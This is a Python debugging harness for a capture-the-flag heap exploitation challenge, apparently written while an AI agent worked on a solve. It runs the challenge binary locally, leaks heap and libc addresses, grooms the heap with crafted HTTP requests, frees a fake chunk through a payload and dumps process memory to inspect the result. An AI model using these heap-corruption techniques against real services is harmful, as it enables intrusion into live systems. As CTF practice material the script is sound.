#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import signal
import struct
import subprocess
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


remote = load("s52remote", ROOT / "solve" / "attempt-codex-52" / "source_self_remote.py")
p9 = remote.p9
s52 = remote.s52


def u64(buf: bytes) -> int:
    return struct.unpack("<Q", buf)[0]


def i32(buf: bytes) -> int:
    return struct.unpack("<i", buf)[0]


def read_mem(pid: int, addr: int, n: int) -> bytes:
    fd = os.open(f"/proc/{pid}/mem", os.O_RDONLY)
    try:
        return os.pread(fd, n, addr)
    finally:
        os.close(fd)


def dump_heap(pid: int, heap_base: int, fake_start: int, fake_end: int, label: str) -> None:
    print(f"\n[{label}] fake_range={fake_start:#x}..{fake_end:#x}", flush=True)
    blob = read_mem(pid, heap_base, 0x30000)
    for off in range(0, len(blob) - 0x140, 0x10):
        size = u64(blob[off + 8 : off + 16])
        chunk = heap_base + off
        user = chunk + 0x10
        if (size & ~0xF) not in (0x20, 0x30, 0x40, 0x80, 0x90, 0x120, 0x130, 0x3800, 0x3900):
            continue
        overlaps = fake_start <= chunk < fake_end or fake_start <= user < fake_end
        if not overlaps and (size & ~0xF) not in (0x80, 0x120):
            continue
        if (size & ~0xF) == 0x80:
            nextp = u64(blob[off + 0x10 : off + 0x18])
            fdno = i32(blob[off + 0x80 : off + 0x84])
            print(
                f"  worker? chunk={chunk:#x} off={off:#x} size={size:#x} "
                f"user={user:#x} next={nextp:#x} fd={fdno} overlaps={overlaps}",
                flush=True,
            )
        elif (size & ~0xF) == 0x120:
            stackp = u64(blob[off + 0x40 : off + 0x48])
            print(
                f"  helper? chunk={chunk:#x} off={off:#x} size={size:#x} "
                f"stack={stackp:#x} overlaps={overlaps}",
                flush=True,
            )
        elif overlaps:
            print(f"  chunk={chunk:#x} off={off:#x} size={size:#x} overlaps=True", flush=True)


def dump_fake_region(pid: int, fake_start: int, label: str) -> None:
    print(f"\n[{label}] fake region chunks", flush=True)
    base = fake_start - 0x20
    blob = read_mem(pid, base, 0x900)
    for rel in range(0, len(blob) - 0x20, 0x10):
        addr = base + rel
        size = u64(blob[rel + 8 : rel + 16])
        if size == 0 or size == 0x4343434343434343:
            continue
        if (size & ~0xF) > 0x1000 and (size & ~0xF) not in (0x3800,):
            continue
        print(
            f"  hdr={addr:#x} rel_fake={addr - fake_start:#x} "
            f"prev={u64(blob[rel:rel + 8]):#x} size={size:#x} "
            f"q2={u64(blob[rel + 16:rel + 24]):#x} q3={u64(blob[rel + 24:rel + 32]):#x}",
            flush=True,
        )


def main() -> int:
    handout = ROOT / "handout" / "pwn_echo-chamber"
    proc = subprocess.Popen(
        ["./chal"],
        cwd=handout,
        env={**os.environ, "GLIBC_TUNABLES": p9.TUNABLES},
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
        start_new_session=True,
    )
    socks = []
    try:
        p9.wait_server(proc)
        t = remote.Target("127.0.0.1", 9999, False)
        heap_base, libc_base = remote.p7_leak_host(t, True, keep_open=False)
        print(f"p7_done heap={heap_base:#x} libc={libc_base:#x}", flush=True)

        old_len = int(os.environ.get("OLD_LEN", "0x1f000"), 0)
        old_tail = int(os.environ.get("OLD_TAIL", "0x800"), 0)
        burn = int(os.environ.get("BURN", "8"), 0)
        p9.VICTIM_LEN = old_len
        p9.VICTIM_PRIME = old_len - old_tail
        p9.P_TO_A_CHUNK = old_len
        p9.P_TO_B_CHUNK = old_len + 0x40

        remote.prewarm_hlast(t, p9.PRESPAWN)
        for i in range(burn):
            socks.append(remote.blocked_post_hlast(t, f"/P7BURN{i}", 0x400, b"Q"))
            time.sleep(0.005)

        old_source_body = heap_base + int(os.environ.get("OLD_S_OFF", "0x27d0"), 0)
        old_victim_body = heap_base + int(os.environ.get("OLD_P_OFF", "0x3b80"), 0)
        old_source = remote.blocked_post_hlast(t, "/SRC23", -1, p9.SRC_MARKER); socks.append(old_source); time.sleep(0.03)
        for i in range(7):
            socks.append(remote.blocked_post_hlast(t, f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
        old_victim = remote.blocked_post_hlast(t, "/VICTIM15", p9.VICTIM_LEN, b"V" * p9.VICTIM_PRIME); socks.append(old_victim); time.sleep(0.03)
        for i in range(7):
            socks.append(remote.blocked_post_hlast(t, f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
        old_trigger = remote.two_header_trigger_hlast(t); socks.append(old_trigger); time.sleep(0.05)
        for i in range(7):
            socks.append(remote.blocked_post_hlast(t, f"/FILLC{i}", 0x400, b"C")); time.sleep(0.005)
        time.sleep(0.2)

        fake_start = old_victim_body + p9.FAKE_CHUNK_OFF
        fake_end = fake_start + p9.FAKE_SIZE
        remote.debug_old_p9_layout(proc.pid, heap_base, p9.VICTIM_LEN)
        dump_heap(proc.pid, heap_base, fake_start, fake_end, "before old fake free")

        old_payload = remote.build_host_old_payload_post_p7(
            old_source_body,
            old_victim_body,
            p9.VICTIM_LEN,
            p9.VICTIM_LEN + 0x40,
        )
        old_source.sendall(old_payload[len(p9.SRC_MARKER):]); time.sleep(0.05)
        dump_heap(proc.pid, heap_base, fake_start, fake_end, "after payload before trigger")
        old_trigger.sendall(b"\r\n")
        tr = remote.recv_until(old_trigger, b"Try Harder.\n", limit=0x1000)
        print(f"old_trigger_ok={b'Try Harder.' in tr} proc={proc.poll()}", flush=True)
        time.sleep(0.2)
        if proc.poll() is None:
            dump_heap(proc.pid, heap_base, fake_start, fake_end, "after old fake free")
            makers = [
                ("source", lambda: remote.blocked_post_hfirst(t, "/S52SRC", -1, s52.SRC_MARK)),
                *[
                    (f"filler{i}", lambda i=i: remote.blocked_post_hfirst(t, f"/S52F{i:02d}", 1024, b"Z"))
                    for i in range(7)
                ],
                ("pad", lambda: remote.host_only_pad(t)),
                *[
                    (f"filler{i}", lambda i=i: remote.blocked_post_hfirst(t, f"/S52F{i:02d}", 1024, b"Z"))
                    for i in range(7, 14)
                ],
                ("trigger", lambda: remote.malformed_host_trigger_partial(t)),
            ]
            for name, maker in makers:
                try:
                    s = maker()
                    socks.append(s)
                    print(f"{name}_connected proc={proc.poll()}", flush=True)
                    time.sleep(0.12)
                    if proc.poll() is None and name == "source":
                        dump_fake_region(proc.pid, fake_start, "after source allocation")
                    if proc.poll() is not None:
                        break
                except Exception as e:
                    print(f"{name}_connect_failed={e!r} proc={proc.poll()}", flush=True)
                    break
            if proc.poll() is None:
                dump_heap(proc.pid, heap_base, fake_start, fake_end, "after source-self allocs")
        if proc.poll() is not None and proc.stderr:
            print(proc.stderr.read().decode(errors="replace"), flush=True)
        return 0
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass
        if proc.poll() is None:
            try:
                os.killpg(proc.pid, signal.SIGKILL)
            except ProcessLookupError:
                pass
            try:
                proc.wait(timeout=1)
            except subprocess.TimeoutExpired:
                pass


if __name__ == "__main__":
    raise SystemExit(main())
